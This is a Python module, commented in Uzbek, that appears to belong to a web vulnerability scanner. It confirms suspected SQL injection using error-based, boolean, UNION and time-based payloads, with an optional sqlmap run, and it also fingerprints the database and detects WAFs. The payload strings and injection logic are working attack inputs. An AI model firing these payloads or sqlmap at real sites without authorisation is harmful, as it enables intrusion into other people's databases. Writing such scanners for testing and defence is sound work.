"""SQLi ko'p-texnikali tasdiqlash (confirmation) + DBMS fingerprint + WAF aniqlash.

ML model shubha qilgач, SQLi to'rtta mustaqil, deterministik texnika bilan qayta tekshiriladi.
Injektsiya har qanday nuqtaга (URL, POST tana, HTTP sarlavha, JSON) `injector` orqали yuboriladi,
shuning uchun bitta mantiq barcha injektsiya nuqtalarида ishlaydi.

Texnikalar: error-based, boolean-based, union-based, time-based (+ ixtiyoriy sqlmap).
Qo'shimcha: DBMS turini (MySQL/PostgreSQL/SQLite/MSSQL/Oracle) va WAF/filtrni aniqlash.
"""
import re
from difflib import SequenceMatcher

from .features import SQL_ERROR_RE

MARKER = "UQ7M4RKZ"

# DBMS imzolari (xato matnlari bo'yicha)
DBMS_SIGS = [
    ("MySQL/MariaDB", re.compile(r"(you have an error in your sql syntax|mysql_fetch|mysqli|MariaDB|MySQL server)", re.I)),
    ("PostgreSQL", re.compile(r"(postgresql|pg_query|syntax error at or near|unterminated quoted string|PSQLException)", re.I)),
    ("SQLite", re.compile(r"(sqlite3?\.|SQLITE_ERROR|unrecognized token|no such table|near \".*\": syntax error)", re.I)),
    ("MS SQL Server", re.compile(r"(SQLSTATE|Microsoft OLE DB|Unclosed quotation mark|ODBC SQL Server|System\.Data\.SqlClient)", re.I)),
    ("Oracle", re.compile(r"(ORA-\d{4,5}|Oracle error|quoted string not properly terminated)", re.I)),
]
WAF_SIG = re.compile(r"(mod_?security|web application firewall|request (blocked|denied)|cloudflare|"
                     r"access denied|incapsula|sucuri|akamai|forbidden by rule|406 not acceptable)", re.I)
WAF_STATUS = {403, 406, 419, 429, 501, 999}


def _sim(a, b):
    return SequenceMatcher(None, a[:4000], b[:4000]).ratio()


def fingerprint_dbms(text):
    for name, rx in DBMS_SIGS:
        if rx.search(text or ""):
            return name
    return None


def detect_waf(status, body):
    if status in WAF_STATUS or WAF_SIG.search(body or ""):
        return True
    return False


def _load_payloads():
    """wordlists/sqli_payloads.txt dan qo'shimcha payloadlar (bo'lsa)."""
    import os
    p = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "wordlists", "sqli_payloads.txt")
    out = []
    try:
        with open(p, encoding="utf-8") as f:
            for ln in f:
                ln = ln.rstrip("\n")
                if ln and not ln.startswith("#"):
                    out.append(ln)
    except OSError:
        pass
    return out


# --- 1) error-based ---
def check_error(inject, base_body):
    builtin = ["1'", "1\"", "1')", "1'%", "1' OR '", "1`"]
    payloads = list(dict.fromkeys(builtin + _load_payloads()))   # wordlist bilan kengaytirilgan, takrorsiz
    for payload in payloads:
        body, status, _ = inject(payload)
        if SQL_ERROR_RE.search(body) and not SQL_ERROR_RE.search(base_body):
            sig = SQL_ERROR_RE.search(body)
            return True, f"'{payload}' -> SQL xato: {sig.group(0)[:40]}", body
    return False, "", ""


# --- 2) boolean-based ---
def check_boolean(inject, base_body):
    pairs = [
        ("1' OR '1'='1' -- ", "1' AND '1'='2' -- "),
        ("1%' OR '1'='1' -- ", "1%' AND '1'='2' -- "),
        ("1' OR 1=1 -- ", "1' AND 1=2 -- "),
        ("1 OR 1=1", "1 AND 1=2"),
    ]
    for ptrue, pfalse in pairs:
        tb, ts, _ = inject(ptrue)
        fb, fs, _ = inject(pfalse)
        if ts != 200 or fs != 200 or not tb or not fb:
            continue
        if _sim(tb, fb) < 0.9 and _sim(fb, base_body) > _sim(tb, base_body):
            return True, f"rost('{ptrue.strip()}') ≠ yolg'on('{pfalse.strip()}'), o'xshashlik={_sim(tb, fb):.2f}"
    return False, ""


# --- 3) union-based ---
def check_union(inject, base_body):
    for ncols in range(1, 11):
        cols = ",".join([f"'{MARKER}'" if i == 0 else "NULL" for i in range(ncols)])
        for pref in ["nonexistent' UNION SELECT ", "-1 UNION SELECT ", "nonexistent%' UNION SELECT "]:
            body, status, _ = inject(f"{pref}{cols} -- ")
            if MARKER in body and MARKER not in base_body:
                return True, f"{ncols} ustun -> marker aks etdi (UNION SELECT)"
    return False, ""


# --- 4) time-based ---
def check_time(inject, base_time, threshold=2.5):
    payloads = [
        "1' OR SLEEP(3) -- ", "1'; WAITFOR DELAY '0:0:3' -- ",
        "1' OR pg_sleep(3) -- ", "1' OR 1=(SELECT 1 FROM pg_sleep(3)) -- ",
    ]
    for p in payloads:
        _, status, dt = inject(p)
        if dt >= max(threshold, base_time + 2.0):
            return True, f"'{p.strip()}' -> javob {dt:.1f}s kechikdi (time-based blind)"
    return False, ""


def check_sqlmap(url, param, timeout=150):
    """Tashqi vosita sqlmap (ixtiyoriy)."""
    import shutil
    import subprocess
    from .dynamic_scanner import _set_param
    if not shutil.which("sqlmap"):
        return False, "sqlmap o'rnatilmagan"
    target = _set_param(url, param, "1")
    try:
        out = subprocess.run(
            ["sqlmap", "-u", target, "-p", param, "--batch", "--level=1", "--risk=1",
             "--technique=BEU", "--timeout=8", "--retries=0", "-v0", "--flush-session"],
            capture_output=True, text=True, timeout=timeout).stdout
    except (subprocess.SubprocessError, OSError) as e:
        return False, f"sqlmap xatosi: {e}"
    if "is vulnerable" in out or f"Parameter: {param}" in out:
        dbms = ""
        for line in out.splitlines():
            if "back-end DBMS" in line:
                dbms = line.split(":")[-1].strip()
        return True, f"sqlmap: '{param}' zaif" + (f", DBMS: {dbms}" if dbms else "")
    return False, "sqlmap zaiflik topmadi"


def verify_sqli(inject, do_time=True, use_sqlmap=False, sqlmap_args=None):
    """inject(value)->(body,status,time). Natija: {confirmed, techniques, dbms, waf}."""
    base_body, base_status, base_time = inject("1")
    techniques = []
    err_body = ""

    ok, detail, eb = check_error(inject, base_body)
    if ok:
        techniques.append(("error-based", detail))
        err_body = eb
    for name, fn in [("boolean-based", lambda: check_boolean(inject, base_body)),
                     ("union-based", lambda: check_union(inject, base_body))]:
        try:
            ok, detail = fn()
            if ok:
                techniques.append((name, detail))
        except Exception:  # noqa: BLE001
            pass
    if do_time:
        try:
            ok, detail = check_time(inject, base_time)
            if ok:
                techniques.append(("time-based", detail))
        except Exception:  # noqa: BLE001
            pass
    if use_sqlmap and sqlmap_args:
        try:
            ok, detail = check_sqlmap(*sqlmap_args)
            if ok:
                techniques.append(("sqlmap (tashqi vosita)", detail))
        except Exception:  # noqa: BLE001
            pass

    # DBMS fingerprint: xato javobidан yoki buzuq-qo'shtirnoq zondidан
    dbms = fingerprint_dbms(err_body)
    if not dbms:
        qb, _, _ = inject("1'")
        dbms = fingerprint_dbms(qb)
    # WAF aniqlash
    wb, ws, _ = inject("1' OR '1'='1' UNION SELECT NULL-- ")
    waf = detect_waf(ws, wb)

    return {"confirmed": len(techniques) > 0, "techniques": techniques, "count": len(techniques),
            "dbms": dbms, "waf": waf}
